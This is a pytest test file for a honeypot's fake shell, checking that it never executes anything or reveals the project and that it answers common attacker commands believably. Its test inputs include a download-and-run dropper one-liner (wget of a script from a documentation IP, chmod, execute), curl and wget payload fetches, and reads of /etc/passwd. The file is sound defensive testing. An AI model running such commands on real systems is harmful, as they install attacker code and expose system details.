"""Tests for honeypot/fake_shell.py.

Two kinds of promise are checked here:
  * safety  - the shell can never execute anything or reveal the project;
  * realism - common attacker commands get believable, consistent answers.
"""

import ast
from pathlib import Path

import pytest

from honeypot.fake_shell import MAX_PIPELINE_COMMANDS, FakeShell, HostProfile

SOURCE = Path(__file__).resolve().parents[1] / "honeypot" / "fake_shell.py"
ENV_VARS = ("SENSOR_HOSTNAME", "SENSOR_KERNEL", "SENSOR_KERNEL_VERSION",
            "SENSOR_CPU_MODEL", "SENSOR_UBUNTU_RELEASE")

# Commands bots commonly run straight after logging in.
RECON_COMMANDS = [
    "uname -a", "whoami", "id", "hostname", "pwd", "ls -la /", "cat /etc/passwd",
    "cat /etc/os-release", "cat /proc/cpuinfo", "cat /proc/meminfo", "free -h",
    "nproc", "uptime", "w", "ps aux", "ip a", "history", "which wget",
    "wget http://203.0.113.9/x.sh", "curl -O https://example.invalid/bot",
]


@pytest.fixture(autouse=True)
def clean_env(monkeypatch):
    """Make every test independent of SENSOR_* variables on the machine running it."""
    for name in ENV_VARS:
        monkeypatch.delenv(name, raising=False)


@pytest.fixture
def shell():
    return FakeShell()


# ------------------------------------------------------------------ safety

def test_module_imports_nothing_that_can_execute():
    tree = ast.parse(SOURCE.read_text(encoding="utf-8"))
    imported = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            imported.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom):
            imported.add((node.module or "").split(".")[0])
    allowed = {"__future__", "os", "posixpath", "re", "shlex", "dataclasses", "datetime"}
    assert imported <= allowed, f"unexpected imports: {imported - allowed}"


def test_module_never_calls_dangerous_functions():
    tree = ast.parse(SOURCE.read_text(encoding="utf-8"))
    banned_names = {"eval", "exec", "compile", "open", "__import__"}
    banned_attrs = {"system", "popen", "spawnl", "spawnv", "execv", "execve",
                    "execl", "fork", "remove", "unlink", "rmdir"}
    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            func = node.func
            if isinstance(func, ast.Name):
                assert func.id not in banned_names, f"calls {func.id}()"
            if isinstance(func, ast.Attribute):
                assert func.attr not in banned_attrs, f"calls .{func.attr}()"


@pytest.mark.parametrize("command", RECON_COMMANDS)
def test_output_never_mentions_the_project(shell, command):
    output = shell.handle(command).output.lower()
    assert "maplepot" not in output
    assert "honeypot" not in output


def test_default_identity_is_generic():
    host = HostProfile()
    assert host.hostname == "ubuntu-server"
    # The real sensor's hostname must only ever come from the server's private settings.
    assert "vm-" not in SOURCE.read_text(encoding="utf-8")


# ---------------------------------------------------------- host identity

def test_identity_comes_from_environment(monkeypatch):
    monkeypatch.setenv("SENSOR_HOSTNAME", "box-42")
    monkeypatch.setenv("SENSOR_KERNEL", "9.9.9-test")
    monkeypatch.setenv("SENSOR_CPU_MODEL", "Test CPU 3000")
    shell = FakeShell()
    assert shell.handle("hostname").output == "box-42\n"
    assert shell.handle("cat /etc/hostname").output == "box-42\n"
    assert "box-42 9.9.9-test" in shell.handle("uname -a").output
    assert "Test CPU 3000" in shell.handle("cat /proc/cpuinfo").output
    assert shell.prompt == "root@box-42:~# "


def test_explicit_profile_overrides_environment(monkeypatch):
    monkeypatch.setenv("SENSOR_HOSTNAME", "from-env")
    shell = FakeShell(host=HostProfile(hostname="from-code"))
    assert shell.handle("hostname").output == "from-code\n"


@pytest.mark.parametrize("flags, expected", [
    ("", "Linux\n"),
    ("-r", "6.8.0-1021-oracle\n"),
    ("-m", "x86_64\n"),
    ("-n", "ubuntu-server\n"),
])
def test_uname_flags(shell, flags, expected):
    assert shell.handle(f"uname {flags}").output == expected


# ------------------------------------------------------------- user/state

def test_root_and_normal_user_prompts():
    assert FakeShell("root").prompt.endswith(":~# ")
    assert FakeShell("admin").prompt.endswith(":~$ ")
    assert "uid=0(root)" in FakeShell("root").handle("id").output
    assert "uid=1000(admin)" in FakeShell("admin").handle("id").output


def test_cd_changes_directory_and_prompt(shell):
    shell.handle("cd /tmp")
    assert shell.handle("pwd").output == "/tmp\n"
    assert ":/tmp# " in shell.prompt
    shell.handle("cd ..")
    assert shell.handle("pwd").output == "/\n"
    shell.handle("cd")
    assert shell.handle("pwd").output == "/root\n"


@pytest.mark.parametrize("target, error", [
    ("/nope", "No such file or directory"),
    ("/etc/passwd", "Not a directory"),
])
def test_cd_errors_leave_directory_unchanged(shell, target, error):
    assert error in shell.handle(f"cd {target}").output
    assert shell.handle("pwd").output == "/root\n"


def test_sessions_do_not_share_state():
    first, second = FakeShell("admin"), FakeShell("root")
    first.handle("cd /tmp")
    assert second.handle("pwd").output == "/root\n"
    assert "/home/admin" not in second.dirs
    assert second.handle("history").output == "    1  pwd\n    2  history\n"  # no "cd /tmp"


def test_history_lists_commands_in_order(shell):
    shell.handle("whoami")
    shell.handle("uname -a")
    assert shell.handle("history").output == (
        "    1  whoami\n    2  uname -a\n    3  history\n")


# --------------------------------------------------------------- downloads

def test_wget_by_name_records_url_and_fails(shell):
    result = shell.handle("wget http://bad.example/x.sh")
    assert result.downloads == ["http://bad.example/x.sh"]
    assert "unable to resolve host address 'bad.example'" in result.output


def test_wget_by_ip_times_out(shell):
    result = shell.handle("wget http://203.0.113.9:8080/bot")
    assert result.downloads == ["http://203.0.113.9:8080/bot"]
    assert "Connecting to 203.0.113.9:8080... failed: Connection timed out." in result.output


def test_curl_records_url_and_fails(shell):
    result = shell.handle("curl -s -O https://203.0.113.9/miner")
    assert result.downloads == ["https://203.0.113.9/miner"]
    assert "Failed to connect to 203.0.113.9 port 443" in result.output


def test_classic_dropper_one_liner(shell):
    result = shell.handle("cd /tmp; wget http://203.0.113.9/x.sh; chmod +x x.sh; ./x.sh")
    assert result.downloads == ["http://203.0.113.9/x.sh"]
    assert result.output.endswith("-bash: ./x.sh: No such file or directory\n")
    assert shell.cwd == "/tmp"


# --------------------------------------------------------- parsing/chaining

def test_semicolon_and_double_ampersand_run_each_command(shell):
    assert shell.handle("whoami; hostname && pwd").output == "root\nubuntu-server\n/root\n"


def test_pipes_filter_output(shell):
    assert shell.handle("cat /proc/cpuinfo | grep 'model name' | wc -l").output == "2\n"
    assert shell.handle("cat /etc/passwd | head -n 1").output == "root:x:0:0:root:/root:/bin/bash\n"
    assert shell.handle("cat /etc/passwd | grep -v nologin | wc -l").output == "3\n"


def test_sudo_and_variable_prefixes_are_ignored(shell):
    assert shell.handle("sudo whoami").output == "root\n"
    assert shell.handle("LANG=C id").output.startswith("uid=0(root)")


def test_exit_ends_session_and_stops_the_line(shell):
    result = shell.handle("exit; whoami")
    assert result.exit is True
    assert result.output == ""


@pytest.mark.parametrize("command, expected", [
    ("foo", "-bash: foo: command not found\n"),
    ("./run.sh", "-bash: ./run.sh: No such file or directory\n"),
    ("sh payload.sh", "sh: payload.sh: No such file or directory\n"),
    ("chmod 777 /tmp/x", ""),
])
def test_unknown_and_silent_commands(shell, command, expected):
    assert shell.handle(command).output == expected


# ------------------------------------------------------------ robustness

@pytest.mark.parametrize("line", ["", "   ", "echo 'unclosed", '"', "|", ";;;", "\x00\x1b[2J"])
def test_odd_input_never_crashes(shell, line):
    result = shell.handle(line)
    assert isinstance(result.output, str)


def test_huge_one_liner_is_capped(shell):
    result = shell.handle("whoami;" * 1000)
    assert result.output.count("root\n") == MAX_PIPELINE_COMMANDS
